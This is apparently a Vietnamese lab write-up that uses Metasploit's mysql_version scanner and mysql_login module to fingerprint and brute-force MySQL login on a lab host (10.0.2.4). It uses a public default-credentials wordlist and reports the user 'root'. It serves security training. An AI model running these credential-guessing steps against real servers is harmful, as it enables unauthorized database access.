---
title: "LAB D3 - Analyze lỗ hổng MYSQL Reconnaissance"
date: 2021-06-17
categories: 
  - "legal-hacking"
---

Msfdb init

Msfconsole -q

Services -p 3306

Search mysql type:auxiliary

Use auxiliary/scanner/MySQL\_version

Set RHOSTS 10.0.2.4

run

Search MySQL type: auxiliary

Use auxiliary/scanner/mysql\_login

Options

Thực hành thôi.

┌──(root💀kali)-\[~\]

└─# msfdb init  

\[i\] Database already started

\[i\] The database appears to be already configured, skipping initialization

┌──(root💀kali)-\[~\]

└─# msfconsole -q

![](images/anh-51.png)

Khởi chạy msf database và msfconsole

Scan port sql 3306

sf6 > services -p 3306

msf6 > search mysql type:auxiliary

![](images/anh-52.png)

msf6 > use auxiliary/scanner/mysql/mysql\_version

![](images/anh-53.png)

chúng ta dùng mysql\_login để khai thác.

 msf6 auxiliary(scanner/mysql/mysql\_version) > use auxiliary/scanner/mysql/mysql\_login

![](images/anh-54.png)

Chúng ta khai thác login cần có wordlist user nên chúng download về.

![](images/anh-55.png)

https://github.com/danielmiessler/SecLists/blob/master/Passwords/Default-Credentials/mysql-betterdefaultpasslist.txt

chúng ta copy nội dung ra và tạo file txt có tên là mysqlpass.txt, dán nội dung vào

![](images/anh-56.png)

Save lại  Desktop  cho tiện dùng.

Sau khi có file user rồi chúng ta set user\_file vào.

![](images/anh-57.png)

Run đợi kết quả.

![](images/anh-58.png)

Kết quả user là:root
